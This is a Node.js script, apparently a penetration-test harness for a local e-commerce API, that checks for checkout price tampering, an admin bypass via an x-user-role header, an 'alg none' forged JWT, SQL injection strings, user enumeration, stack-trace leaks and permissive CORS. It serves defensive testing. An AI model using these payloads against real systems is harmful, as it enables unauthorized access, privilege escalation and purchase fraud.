const G = 'http://localhost:8000', rnd = Date.now(); const out = {};
const raw = async (url, opt = {}) => { const r = await fetch(url, opt); const t = await r.text(); let b = t; try { b = JSON.parse(t) } catch {} return { status: r.status, headers: r.headers, body: b, text: t } };
const J = (url, method, body, headers = {}) => raw(url, { method, headers: { 'Content-Type': 'application/json', ...headers }, body: body === undefined ? undefined : JSON.stringify(body) });
(async () => {
  const login = await J(`${G}/api/auth/login`, 'POST', { correo: 'jd@nexo.com', password: 'password123' });
  const tok = login.body.token, jdId = login.body.usuario.id_usuario, A = { Authorization: `Bearer ${tok}` };

  // T1: manipulación de precio en checkout (precio enviado por el cliente)
  const cat = await raw(`${G}/api/catalog/products/orbit-watch`); const realPrice = cat.body.precio ?? cat.body.producto?.precio;
  const co = await J(`${G}/api/orders/checkout`, 'POST', { items: [{ id_producto: 'orbit-watch', nombre: 'Orbit Watch S2', categoria: 'Smart', cantidad: 1, precio_unitario: 0.01 }], direccion_envio: 'Calle 1 # 2-3, Bogotá' }, A);
  out.T1_checkout_precio_manipulado = { precio_real_catalogo: realPrice, precio_enviado: 0.01, status: co.status, total_orden: co.body?.total ?? co.body?.orden?.total ?? co.body?.pedido?.total ?? JSON.stringify(co.body).slice(0, 160) };

  // T2: bypass de rol ADMIN por cabecera x-user-role (anónimo)
  const b1 = await raw(`${G}/api/catalog/admin/products`, { headers: { 'x-user-role': 'ADMIN' } });
  const b2 = await raw(`http://localhost:8003/api/catalog/admin/products`, { headers: { 'x-user-role': 'ADMIN' } });
  const c1 = await raw(`${G}/api/catalog/admin/products`, { headers: A });
  const c0 = await raw(`${G}/api/catalog/admin/products`);
  out.T2_admin_por_cabecera = { gateway_anonimo_con_x_user_role: b1.status, directo_8003_con_x_user_role: b2.status, control_cliente_jd_token: c1.status, control_sin_nada: c0.status, filas_expuestas: Array.isArray(b1.body) ? b1.body.length : (b1.body?.productos?.length ?? null) };

  // T3: JWT con alg none (forja de rol ADMIN) sobre ruta protegida
  const b64 = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
  const forged = `${b64({ alg: 'none', typ: 'JWT' })}.${b64({ id_usuario: jdId, correo: 'x@x', rol: 'ADMIN', exp: 9999999999 })}.`;
  const f = await raw(`${G}/api/orders`, { headers: { Authorization: `Bearer ${forged}` } });
  out.T3_jwt_alg_none = { status: f.status };

  // T4: inyección SQL en búsqueda y categoría
  const s1 = await raw(`${G}/api/catalog/products?busqueda=${encodeURIComponent("' OR '1'='1")}`);
  const s2 = await raw(`${G}/api/catalog/products?categoria=${encodeURIComponent("1' OR '1'='1")}`);
  out.T4_sqli = { busqueda_status: s1.status, busqueda_items: Array.isArray(s1.body) ? s1.body.length : s1.body?.productos?.length ?? JSON.stringify(s1.body).slice(0,80), categoria_status: s2.status, categoria_items: Array.isArray(s2.body) ? s2.body.length : s2.body?.productos?.length ?? JSON.stringify(s2.body).slice(0,80) };

  // T5: enumeración de usuarios
  const e1 = await J(`${G}/api/auth/login`, 'POST', { correo: 'noexiste@x.com', password: 'x' });
  const e2 = await J(`${G}/api/auth/login`, 'POST', { correo: 'jd@nexo.com', password: 'x' });
  const e3 = await J(`${G}/api/auth/register`, 'POST', { correo: 'jd@nexo.com', password: 'x' });
  out.T5_enumeracion = { login_usuario_inexistente: [e1.status, e1.body.error], login_password_mala: [e2.status, e2.body.error], registro_correo_existente: [e3.status, e3.body.error] };

  // T6: fuga de información en error de JSON mal formado
  const m = await raw(`${G}/api/auth/login`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{"correo": ' });
  out.T6_error_json = { status: m.status, expone_stack: /\n\s+at /.test(m.text), fragmento: m.text.slice(0, 120).replace(/\n/g, ' ') };

  // T7: cabeceras de seguridad y CORS
  const h = await raw(`${G}/health`, { headers: { Origin: 'https://evil.example' } });
  out.T7_cabeceras = { x_powered_by: h.headers.get('x-powered-by'), csp: h.headers.get('content-security-policy'), x_frame: h.headers.get('x-frame-options'), hsts: h.headers.get('strict-transport-security'), cors_origen_malicioso: h.headers.get('access-control-allow-origin') };
  const hd = await raw(`http://localhost:8003/health`, { headers: { Origin: 'https://evil.example' } });
  out.T7b_cors_directo_8003 = hd.headers.get('access-control-allow-origin');

  console.log(JSON.stringify(out, null, 2));
})().catch(e => console.log('ERROR', e.message));
